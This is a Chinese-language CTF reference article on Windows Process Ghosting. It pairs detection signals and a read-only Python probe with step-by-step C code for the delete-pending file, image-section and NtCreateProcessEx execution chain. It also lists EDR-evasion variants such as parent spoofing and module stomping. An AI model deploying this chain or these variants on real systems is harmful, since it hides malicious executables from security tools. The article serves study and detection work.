---
title: "CTF Pwn - Process Ghosting"
categories: ["pwn"]
topics:
  - "delete-pending 文件与 SEC_IMAGE section 的时序"
  - "NtCreateProcessEx 以 image section 建进程"
  - "已删除文件支撑的映像执行"
  - "进程创建通知与文件扫描缺口"
signals:
  - "磁盘上不存在进程主模块文件，但进程仍在运行"
  - "GetMappedFileName 对主模块返回失败或空路径"
  - "进程创建通知回调里 FileObject 指向已删除文件"
  - "同一句柄上先 NtSetInformationFile(FileDispositionInformation) 后 NtCreateSection(SEC_IMAGE)"
  - "STATUS_DELETE_PENDING 或 STATUS_FILE_DELETED 出现在进程启动前后的返回码里"
  - "进程创建事件晚于首个线程插入，二者可相差数百毫秒"
  - "主模块 image section 与磁盘副本哈希不一致，且磁盘副本已无法打开"
load_when: "样本运行后磁盘映像缺失、主模块路径不可解析，需要判断是否为删除挂起映像并复现该执行链时加载本文"
---

# CTF Pwn - Process Ghosting

> **适用版本**：Windows 7 SP1 至 Windows 11 24H2/25H2 与 Server 2012 R2–2025；NtCreateProcessEx 以 section 建进程的语义在 NT 6.1–10.0 间保持稳定，实际可利用性取决于 EDR 是否做 image section 与磁盘的一致性校验
> **最后更新**：2026-12-14
> **覆盖**：delete-pending 文件 → SEC_IMAGE section → NtCreateProcessEx → 首个线程插入的完整执行链、各原语参数契约、以及 CTF 环境下的复现与验证判据
> **参考**：Elastic Process Ghosting、NtCreateProcessEx、PsSetCreateProcessNotifyRoutineEx
> **边界**：事务回滚与映射后重写路径见 `pwn-doppelganger-family.md`；纯跨进程 section 映射（不涉及删除挂起）见 `pwn-section-remote-map.md`；线程创建原语本身的取舍见 `pwn-thread-create-primitives.md`

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Process Ghosting 的核心特征是「进程活着、磁盘映像不存在」，因此判据集中在映像来源与删除状态的反常上。逐条按「看到什么 → 意味着什么 → 下一步」执行：

1. 看到进程主模块路径在磁盘上不存在（或路径指向空）→ 意味着映像可能来自已删除文件支撑的 section → 用 `GetMappedFileName` 与 `QueryFullProcessImageNameW` 双路求证，若前者失败而后者成功，优先怀疑 ghosting。
2. 看到 `PsSetCreateProcessNotifyRoutineEx` 的 `PS_CREATE_NOTIFY_INFO.FileObject` 有效但对应文件已删除 → 意味着进程创建通知拿到的是 FILE_OBJECT 而非路径字符串，删除状态可被内核直接观察到 → 导出 FileObject 的 `FileName`、`DeletePending`、`SectionObjectPointer` 三项。
3. 看到进程创建事件时间戳晚于该进程首个线程的创建时间 → 意味着通知挂在首个线程插入而非进程对象创建，属 ghosting/Herpaderping 的共用空窗 → 拉 ETW-TI 与线程创建事件对齐时间线。
4. 看到 `STATUS_DELETE_PENDING` → 意味着文件已被标记删除但仍有句柄未关，删除尚未完成 → 立刻 dump 该进程句柄表，找仍持有的文件句柄。
5. 看到 `STATUS_FILE_DELETED` → 意味着删除已完成，后续打开必然失败，仅存 image section 引用 → 只能从内存取证，转 Volatility3 的 VAD 路径恢复。
6. 看到 `NtSetInformationFile` 以 `FileDispositionInformation` 调用紧随 `NtCreateSection` → 顺序若相反（映射后才设置删除）会返回 `STATUS_CANNOT_DELETE`，说明样本参考的是公开流程 → 记录两者先后，作为链完整性的证据。
7. 看到进程没有任何已加载模块列表中登记的主模块，但 `PEB->ImageBaseAddress` 有值 → 意味着映像由 section 直接建立、绕过 `LdrpInitializeProcess` 的正常登记路径 → dump 主模块头 0x400 字节比对节表。
8. 看到 EDR 在 process creation 事件里报 `process.Ext.defense_evasions` 且文件路径为空 → 意味着厂商已把「image section 与磁盘不一致」做了聚合判定 → 不可依赖「Defender 不报」这一单一信号。
9. 看到样本双击后磁盘只残留一个 0 字节文件、进程却长时间驻留 → 意味着写入发生在 delete-pending 窗口内，内容未落盘 → 抓 `FILE_OBJECT` 的 `SectionObjectPointer->ImageSectionObject` 验证。
10. 看到 DLL 形态的同类样本（宿主已存在、无新进程）→ 意味着可能是 ghosting 的 DLL 变体但需要 `LoadLibrary` 触发 → 转本文「常见变体」第 1 条，并交叉 `pwn-section-remote-map.md`。

## 核心知识点

### 机制：删除挂起只是标记，不是立即销毁

`NtSetInformationFile(FileDispositionInformation)` 把文件置为 delete-pending：此后任何新的 `NtCreateFile` 打开都会失败（通常 `STATUS_DELETE_PENDING`），但**已持有的句柄**仍可读写。这一点是与 `FILE_DELETE_ON_CLOSE` 的分水岭——后者的删除被推迟到最后一个句柄关闭，中间无法再用句柄建立 image section；前者则允许「先置删除、再写内容、再映射」的顺序。

删除限制真正生效的时机是「可执行文件已被映射进 image section 之后」：一旦 section 存在，再设置 disposition 会得到 `STATUS_CANNOT_DELETE`。因此整条链的关键不是「绕过删除保护」，而是**把删除标记放在映射之前**。当最后一个句柄关闭、且 section 仍持有文件引用时，磁盘目录项被移除，但 section 背后的页依旧有效。

### 五个原语的参数契约

| 原语 | 关键参数 | 契约要点 |
| --- | --- | --- |
| `NtCreateFile` | `DesiredAccess` 含 `DELETE`、`FILE_WRITE_DATA`、`SYNCHRONIZE`；`ShareAccess` 全开 | 缺 `DELETE` 后续 disposition 直接 `STATUS_ACCESS_DENIED`；不共享写会后续写失败 |
| `NtSetInformationFile` | `FileDispositionInformation`（`FILE_DISPOSITION_INFORMATION{ BOOLEAN DeleteFile; }`） | 只需一个布尔值；Ex 版另有 POSIX 语义与 ON_CLOSE 等 flag，语义以 phnt 声明为准 |
| `NtWriteFile` | 经同一句柄、偏移 0、循环写满 | 写入的是文件的「数据流」，不触发目录项更新 |
| `NtCreateSection` | `SEC_IMAGE`、`PAGE_READONLY`、`SectionAttributes` 含 `SECTION_ALL_ACCESS` | `SEC_IMAGE` 要求目标是合法 PE；页保护由 PE 节表决定，与后续 Win32 保护参数无关 |
| `NtCreateProcessEx` | `SectionHandle`、`Flags=0`、父进程句柄 | 参数顺序以 phnt 的 `NtCreateProcessEx` 声明为准（`Flags` 在 `SectionHandle` 之前）；section 一旦传入，进程映像不落盘 |
| 线程原语 | `NtCreateThreadEx`/`RtlCreateUserThread` | 首个线程插入才触发进程创建通知，见下文 |

### 为什么 `FILE_DELETE_ON_CLOSE` 得不到同样的效果

`FILE_DELETE_ON_CLOSE` 的删除动作绑定在「最后一个句柄关闭」这个时刻。若想用该路径完成 ghosting，就必须在句柄关闭前建立 section——但句柄一关，删除立即发生，`NtCreateSection` 的 `FileHandle` 已不可用；若先建 section 再关句柄，则删除发生在映射之后，被 image section 保护阻止，得到 `STATUS_CANNOT_DELETE`。两条子路径都走不通，这就是 Elastic 原文强调「disposition 而非 delete-on-close」的原因。CTF 题面若提示「样本用 delete-on-close 实现」，应直接判为该实现的错误版本，而非另一种成功变体。

### 通知触发点：进程创建事件挂在首个线程插入

`PsSetCreateProcessNotifyRoutineEx` 的回调**不是**在 `NtCreateProcessEx` 返回时触发，而是在首个线程被插入进程时触发。这意味着：

- 仅调用 `NtCreateProcessEx` 而不创建线程，进程对象存在但不会产生 process creation 事件，EDR 的进程侧规则完全空转；
- 事件的 `FileObject` 指向 section 背后的文件——ghosting 时该文件已删除，`FileName` 仍在，`DeletePending` 为真，这是最稳的归因点；
- 回调在创建者线程上下文执行（旧版）或新线程上执行（`PsSetCreateThreadNotifyRoutineEx` 的 NonSystem 变体），因此栈回溯的方向要按版本区分。

### CTF 中的最小复现骨架与前提

复现只需三样：能调用原生 API 的编译环境（`ntdll` 导出或 phnt 头）、一个合法 PE（任何 `exit` 存根即可，不需要真实 payload）、以及能观察结果的取证工具。**不需要**提权：整条链在普通用户对用户可写目录的文件上即可完成，这也是它常被用作「无文件执行」教学样例的原因。需要额外注意的是：镜像必须能通过 PE 校验（`SEC_IMAGE` 会解析节表），手工拼的头部容易在 `NtCreateSection` 处直接失败。

### 时效性：当前版本窗口与失效分层

| 能力/检查点 | 引入窗口 | 当前状态（2026-12） | 说明与被谁取代 |
| --- | --- | --- | --- |
| delete-pending + `SEC_IMAGE` 建进程 | Win7/NT 6.1 起 | 可用 | 设计使然，语义未变；Elastic 2021 披露后微软未改行为 |
| 映射后设置 disposition 返回 `STATUS_CANNOT_DELETE` | Win7 起 | 可用（阻碍项） | 顺序必须「先删除后映射」，写反即失败 |
| `PsSetCreateProcessNotifyRoutineEx` 的 `FileObject` 归因 | Win8 起 | 可用（检测面） | 2021 起被 EDR 广泛采用，2024 仍为主力判据 |
| image section 与磁盘哈希一致性校验 | 2021 后主流 EDR | 条件可用（对抗面） | 与「Defender 单引擎不报」并存，不能据单点下结论 |
| `FILE_DISPOSITION_INFORMATION_EX` 的 POSIX 语义 | Win10 1607 起 | 条件可用 | 改变删除可见性，不改变 section 与通知的时序 |
| 以 `SEC_IMAGE_NO_EXECUTE` 规避 load-image 通知 | Win8/Server2012 起 | 已封堵（对本链） | 该 flag 要求 `PAGE_READONLY` 且不用于建进程映像，改走它等于放弃执行 |
| 「DLL 形态」ghosting | 2021 起有公开讨论 | 条件可用 | 依赖宿主进程的 `LoadLibrary` 时机，稳定性差于 EXE 形态 |
| 现代无文件替代路径 | 2025-04 Waiting Thread Hijacking 等 | 条件可用 | 不新建线程即可执行，绕开首个线程这个归因点，见 `pwn-thread-create-primitives.md` |

## 攻击链与解题流程

### Step 1：确认环境与原语可用

**目的**：锁定构建号、权限与可用的原生 API，决定是走完整 ghosting 还是退化为「仅删除暂存文件」。

**命令**：

```powershell
[Environment]::OSVersion.Version.ToString()
(Get-CimInstance Win32_OperatingSystem).Caption
Get-MpComputerStatus | Select-Object AMRunningMode, RealTimeProtectionEnabled
# 原生 API 可用性：只要 ntdll 导出在，就不必依赖导入表
(Get-Command -Name 'C:\Windows\System32\ntdll.dll').Source
```

```c
// 判断 disposition 与 section 的最小可用性，不落 payload
NTSTATUS st = NtSetInformationFile(hFile, &iosb, &fdi, sizeof(fdi), FileDispositionInformation);
if (st == STATUS_ACCESS_DENIED) { /* 缺 DELETE 访问权，回 Step 2 改 DesiredAccess */ }
```

**失败分支**：构建号低于 6.1 或运行在 AppContainer/沙箱里时，文件写入与原生 API 调用被拦；此时不要硬改流程，直接退化为「内存中建匿名 section + 远程映射」（见 `pwn-section-remote-map.md`），或改为同进程内执行。

### Step 2：建立并置删除挂起的文件

**目的**：拿到一个「外部打不开、自己还能写」的句柄，这是整条链的唯一窗口。

**命令**：

```c
// 以 DELETE 权限打开并保持句柄不关
UNICODE_STRING name; OBJECT_ATTRIBUTES oa; IO_STATUS_BLOCK iosb;
RtlInitUnicodeString(&name, L"\\??\\C:\\tmp\\stage.bin");
InitializeObjectAttributes(&oa, &name, OBJ_CASE_INSENSITIVE, NULL, NULL);

HANDLE hFile = NULL;
NtCreateFile(&hFile,
             DELETE | FILE_WRITE_DATA | FILE_READ_ATTRIBUTES | SYNCHRONIZE,
             &oa, &iosb, NULL, FILE_ATTRIBUTE_NORMAL,
             FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
             FILE_OVERWRITE_IF, FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);

FILE_DISPOSITION_INFORMATION fdi = {0};
fdi.DeleteFile = TRUE;
NtSetInformationFile(hFile, &iosb, &fdi, sizeof(fdi), FileDispositionInformation);
```

**失败分支**：`STATUS_ACCESS_DENIED` 多为 `DesiredAccess` 漏了 `DELETE`；`STATUS_SHARING_VIOLATION` 说明目标文件被别的进程独占打开，换目录或换名；若目录本身不可写（如 `C:\Windows`），改到用户可写路径。置 disposition 失败时立刻停手，不要在「可被外部打开」的窗口里写 payload。

### Step 3：在删除挂起状态下写入映像

**目的**：把合法 PE 写进文件数据流，同时保证磁盘目录项上不出现可被扫描的完整映像。

**命令**：

```c
// 从偏移 0 覆盖写入；句柄处于 delete-pending，外部无法打开
LARGE_INTEGER off = {0};
NtWriteFile(hFile, NULL, NULL, NULL, &iosb, pe_buf, pe_len, &off, NULL);
// 可选：NtFlushBuffersFile(hFile, &iosb) 让缓存落盘，但不影响目录项
```

**失败分支**：返回 `STATUS_FILE_DELETED` 说明文件已被彻底删除（可能是 disposition 后被别的路径触发关闭）→ 回到 Step 2 重来；返回 `STATUS_DELETE_PENDING` 说明当前句柄已关、仅剩标记 → 同样重来。写入长度不足会导致 `NtCreateSection` 解析 PE 头失败，务必校验 `e_lfanew` 与节表边界。

### Step 4：建 image section 并派生进程

**目的**：把「已删除文件」变成进程映像来源，这是 ghosting 与「普通内存加载」的本质区别。

**命令**：

```c
LARGE_INTEGER zero = {0};
HANDLE hSection = NULL;
NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, &zero,
                PAGE_READONLY, SEC_IMAGE, hFile);

NtClose(hFile);   // 关闭最后一个句柄：磁盘目录项此刻被移除

HANDLE hProc = NULL;
NTSTATUS st = NtCreateProcessEx(&hProc, PROCESS_ALL_ACCESS, NULL,
                                (HANDLE)-1, 0, hSection, NULL, NULL, FALSE);
// 父进程为当前进程；Flags=0；SectionHandle=hSection
```

**失败分支**：`STATUS_INVALID_IMAGE_FORMAT` → PE 头/节表损坏，用 `dumpbin /headers` 先验证；`STATUS_IMAGE_ALREADY_LOADED` → 同名映像已在系统中，换 `stage` 文件名或先关闭其他 section；`STATUS_INVALID_PARAMETER` → 检查 `NtCreateProcessEx` 的参数顺序（`Flags` 在 `SectionHandle` 之前），不同 phnt 版本声明可能不一致。

### Step 5：首线程插入并验证映像来源

**目的**：完成执行并确认外部可见状态符合 ghosting 特征（路径不可解析、进程存活）。

**命令**：

```c
HANDLE hThread = NULL;
NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, hProc,
                 entry_addr, NULL, 0, 0, 0, 0, NULL);
WaitForSingleObject(hThread, INFINITE);   // 用 exit 存根进程验证链，不要在此处放真实负载
```

```powershell
# 验证：主模块路径不可解析即符合 ghosting 特征
Get-Process -Id 1234 | Select-Object Id, ProcessName, Path
# 事件侧：进程创建事件应带有空路径或 FILE_OBJECT 指向已删除文件
```

**失败分支**：`NtCreateThreadEx` 返回 `STATUS_ACCESS_DENIED` 而进程仍存活 → 进程创建通知回调已被安全产品否决，属预期对抗失败，记录策略而非反复重试；线程立即退出（返回码异常）→ 入口地址或参数块未写，先用最小 `ret` 存根排除映像本身问题，再接入真实内容。

## 常见变体与绕过

1. **DLL 形态 ghosting**：以已删除文件建 `SEC_IMAGE` section，映射进宿主进程后由 `LoadLibrary`/手动映像调用触发。适用差异：不产生新进程，规避进程创建通知；失效条件：DLL 加载会触发 `PsSetLoadImageNotifyRoutine`，且 `SEC_IMAGE_NO_EXECUTE` 路径不可用于执行。
2. **半链擦除（只删不执行）**：只做 Step 2–3，不建 section。适用差异：仅用于抹掉暂存文件，属于清理动作而非执行链；失效条件：句柄未关时仍可被取证工具以 `STATUS_DELETE_PENDING` 观察到，不能当作「无痕」。
3. **匿名 section 替代**：`NtCreateSection` 的 `FileHandle` 为 NULL，由页文件支撑。执行特征与 ghosting 相近但完全没有文件对象；失效条件：跨进程映射需要 `PROCESS_VM_OPERATION`，且匿名可执行映射易被 VAD 扫描识别。
4. **Ex 版 disposition + POSIX 语义**：用 `FILE_DISPOSITION_INFORMATION_EX` 的 POSIX flag 改变删除可见性。适用差异：删除在句柄关闭前即对外不可见；失效条件：`FileDispositionInformationEx` 只在 Win10 1607+ 可控，且 `FORCE_IMAGE_SECTION_CHECK` 等 flag 的存在反而让映射后的删除更容易被拒。
5. **与 Module Stomping 组合**：ghosting 只承载「合法壳」，真实内容在运行后写入已加载模块的 padding。适用差异：磁盘/映像哈希都干净；失效条件：私有页可写引用被 EDR 的 `MmDoesFileHaveUserWritableReferences` 类检查发现。
6. **换线程原语**：把 Step 5 换成 `RtlCreateUserThread`（可指定栈、可挂起），或先建挂起线程再改 `RIP`。适用差异：规避只 hook `NtCreateThreadEx` 的方案；失效条件：线程创建通知与 ETW-TI 对所有原语一视同仁，见 `pwn-thread-create-primitives.md`。
7. **父进程欺骗**：`NtCreateProcessEx` 的 `ParentProcess` 传别的进程句柄，让进程树与参数块指向合法父进程。适用差异：干扰按父进程打分的规则；失效条件：`ParentProcess` 只影响继承与审计字段，不改变 section 来源，无法骗过映像一致性检查。
8. **双进程分工**：A 进程持有 section 并删除文件，B 进程映射并执行。适用差异：把「删除」与「执行」拆到不同 PID，时间线更难对齐；失效条件：句柄跨进程传递需要 `DuplicateHandle`，该调用本身是强信号。
9. **重建 PE 后再走链**：先用合法签名文件做模板，仅替换入口与节内容。适用差异：通过 Authenticode 校验；失效条件：签名只覆盖原文件哈希，替换后校验必然失配，反而增加静态特征。
10. **Linux 对位**：`memfd_create` + `fexecve`，进程的 `/proc/<pid>/exe` 显示 `(deleted)`，与 ghosting 的「路径不可解析」同构。适用差异：无需 TxF/section 语义；失效条件：内核 5.x 后 `memfd` 可执行受 `vm.memfd_noexec` 与发行版策略约束，见 `pwn-memfd-fexecve.md`。

## 工具与脚本模板

1. `dumpbin /headers stage.exe`：在进入 Step 4 前校验 PE 与节表，`SEC_IMAGE` 只接受结构合法的映像。
2. `sigcheck -h stage.exe`：记录原始哈希基线，供后续与 image section 内容比对。
3. Process Hacker / System Informer：查看进程 `Image` 列与「文件已被删除」提示，是最快的肉眼判据。
4. WinDbg `!process <addr> 0`：读 `SectionObject`/`ImageSectionObject`，确认映像来自 section 而非路径。
5. `handle.exe -p <pid>`：枚举句柄，删除挂起期会看到目标文件仍被持有。
6. `Get-MpComputerStatus`：确认 Defender 是否处于实时保护，避免把「未报毒」误判为「链成功」。
7. Volatility3 `windows.vadinfo`：内存镜像里按 VAD 恢复文件路径，验证「路径不存在但页存在」。
8. `logman start ti -p Microsoft-Windows-Threat-Intelligence -o ti.etl`：采集 ETW-TI，用于对齐映射与线程事件（需内核会话权限）。
9. pe-sieve / hollows_hunter：扫描异常映像与未备份模块，作为「ghosting 成功但被检出」的交叉验证。
10. `Get-Process | Where-Object { -not $_.Path }`：一行筛出路径不可解析的进程，作为 triage 起点。
11. 下列只读检查脚本，用于批量定位「主模块文件已消失」的进程。

```python
# ghosting_probe.py —— 只读：筛出主模块路径为空或文件已不存在的进程
# 用法：python ghosting_probe.py [pid ...]；不带参数则遍历全部可见进程
import ctypes
import ctypes.wintypes as wt
import os
import sys

PROCESS_QUERY_LIMITED_INFORMATION = 0x1000
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.OpenProcess.restype = wt.HANDLE
k32.OpenProcess.argtypes = [wt.DWORD, wt.BOOL, wt.DWORD]
k32.QueryFullProcessImageNameW.argtypes = [
    wt.HANDLE, wt.DWORD, wt.LPWSTR, ctypes.POINTER(wt.DWORD)
]
k32.QueryFullProcessImageNameW.restype = wt.BOOL
k32.K32EnumProcesses.argtypes = [
    ctypes.POINTER(wt.DWORD), wt.DWORD, ctypes.POINTER(wt.DWORD)
]
k32.CloseHandle.argtypes = [wt.HANDLE]


def list_pids():
    """通过 K32EnumProcesses 取全部 PID，不依赖第三方库。"""
    buf = (wt.DWORD * 4096)()
    need = wt.DWORD()
    if not k32.K32EnumProcesses(buf, ctypes.sizeof(buf), ctypes.byref(need)):
        return []
    return list(buf)[: need.value // ctypes.sizeof(wt.DWORD)]


def image_path(pid):
    """返回 (是否成功, 路径)。失败本身即为可疑信号，单独标记。"""
    h = k32.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, pid)
    if not h:
        return False, ""
    try:
        buf = ctypes.create_unicode_buffer(32768)
        size = wt.DWORD(len(buf))
        if not k32.QueryFullProcessImageNameW(h, 0, buf, ctypes.byref(size)):
            return False, ""
        return True, buf.value
    finally:
        k32.CloseHandle(h)


def main():
    pids = [int(a) for a in sys.argv[1:]] or list_pids()
    for pid in pids:
        if pid <= 4:
            continue
        ok, path = image_path(pid)
        if not ok:
            print(f"[?] pid={pid:<6} 无法查询映像路径（权限或异常）")
            continue
        exists = bool(path) and os.path.exists(path)
        if not exists:
            # 路径为空或磁盘上不存在：ghosting 的最直接外部特征
            print(f"[!] pid={pid:<6} path={path!r} 文件不存在")


if __name__ == "__main__":
    main()
```

## 易错点与验证

| 错误现象 | 根因 | 验证方法 |
| --- | --- | --- |
| `NtSetInformationFile(FileDispositionInformation)` 返回 `STATUS_ACCESS_DENIED` | `NtCreateFile` 的 `DesiredAccess` 未包含 `DELETE` | 打印 `DesiredAccess` 常量，核对是否含 `0x00010000`（`DELETE`） |
| 映射前一切正常，`NtCreateSection` 返回 `STATUS_INVALID_IMAGE_FORMAT` | 写入的 PE 不完整、节表错位，或写入了非 PE 容器 | `dumpbin /headers` 与内存 dump 头 0x400 字节比对；确认写入长度等于 `SizeOfImage` 所需的最小文件长度 |
| 先建 section 再置 disposition，返回 `STATUS_CANNOT_DELETE` | image section 已建立，删除被保护机制拒绝（公开流程的正确顺序是反的） | 在调用两侧打断点，确认 disposition 的 `iosb.Status` 与 section 句柄的非空状态 |
| 进程创建通知没有触发，但 `NtCreateProcessEx` 成功 | 通知挂在首个线程插入，未创建线程 | 用 `WaitForSingleObject` 卡在 Step 5 之前，观察事件是否出现 |
| `NtCreateProcessEx` 返回 `STATUS_INVALID_PARAMETER` | 参数顺序或 `Flags` 取值与声明不符（不同 phnt 版本声明存在差异） | 对照 phnt 头文件逐参数打印，`Flags` 先于 `SectionHandle` |
| 进程起来了但立即退出，返回码非零 | 入口地址落在未提交页，或参数块/环境块未写入 | 换成只含 `ret` 的存根验证链，再排查参数块；用 WinDbg 首次异常断点捕获 |
| 磁盘上仍能看到完整文件，未进入 delete-pending | 用了 `FILE_DELETE_ON_CLOSE` 或先关句柄，删除时机与预期不符 | `handle.exe` 观察句柄生命周期；用 `STATUS_DELETE_PENDING` 的出现与否区分两条路径 |
| EDR 记录 `process.Ext.defense_evasions` 但 Defender 无告警 | 厂商在进程创建事件里比对 image section 与磁盘，单引擎未覆盖 | 同时采集 ETW-TI 与 process creation 事件，确认告警字段与 `FileName` 为空的相关性 |

## 进阶方向

- **线程侧归因**：ghosting 的空窗由首个线程闭合，因此线程创建原语的差异直接决定检出率，继续读 `pwn-thread-create-primitives.md`；若能完全避开线程创建（Waiting Thread Hijacking，2025-04），空窗会被整体消除。
- **不落盘但需要远程执行**：把 Step 4 的 `SEC_IMAGE` 换成匿名 section 或 pagefile-backed section，配合 `NtMapViewOfSection` 注入已存在进程，见 `pwn-section-remote-map.md`。
- **事务/重写路径的对照**：`pwn-doppelganger-family.md` 给出 Doppelgänging（事务回滚）与 Herpaderping（映射后重写）的时序差，三者的检测判据可互查。
- **线程侧执行面**：`pwn-threadless-injection.md` 与 `pwn-queue-user-apc2.md` 覆盖「不新建线程」的执行面，用于补齐首个线程这个强归因点之后的对抗设计。
- **内存取证**：把 Volatility3 的 VAD 恢复与 `SectionObject` 解析串成流水线，目标是回答「页是谁的、文件在哪、何时删除」三个问题。
- **签名与完整性**：研究 Authenticode 对 section 映射的校验边界，判断「签名合法但映像被替换」能否被一致性检查捕获。

## 参考来源

1. Elastic Security Labs, *Process Ghosting — a new executable image tampering attack*（Gabriel Landau，2021-06-15）：delete-pending 与 image section 时序的原始披露，含与 Hollowing/Doppelgänging/Herpaderping 的对照表。https://www.elastic.co/blog/process-ghosting-a-new-executable-image-tampering-attack （访问于 2026-12-14）
2. jxy-s, *Herpaderping*：把「映射后重写、执行前关闭」的相邻路径讲透，并给出 MSRC 的处理结论，用于区分本文与该变体。https://jxy-s.github.io/herpaderping/ （访问于 2026-12-14）
3. Microsoft Learn, *NtCreateSection*（ntifs）：`SEC_IMAGE`、`SECTION_*` 访问位与 `FileHandle` 语义的权威参数说明。https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntcreatesection （访问于 2026-12-14）
4. Microsoft Learn, *ZwMapViewOfSection*：跨进程映射的句柄权限要求，以及 `SEC_IMAGE` 下 `Win32Protect` 被忽略的说明。https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwmapviewofsection （访问于 2026-12-14）
5. Microsoft Learn, *SetFileInformationByHandle*：`FileDispositionInfo`（=4）与所需 `DELETE` 访问权的 Win32 侧等价说明，附示例代码。https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-setfileinformationbyhandle （访问于 2026-12-14）
6. Microsoft Learn, *PsSetCreateThreadNotifyRoutineEx*：`PsCreateThreadNotifyNonSystem` 回调在新线程上下文执行，旧版在创建者线程执行。https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-pssetcreatethreadnotifyroutineex （访问于 2026-12-14）
7. Black Lantern Security, *Detecting Process Injection*（2024-07-16）：ETW-TI 事件清单与内核回调归因面，用于理解 ghosting 之后仍存在的观测点。https://blog.blacklanternsecurity.com/p/detecting-process-injection （访问于 2026-12-14）
8. hasherezade, *process_ghosting*（PoC 仓库）：原始实现的最小复现顺序，用于核对 Step 2–5 的调用次序。https://github.com/hasherezade/process_ghosting （访问于 2026-12-14）
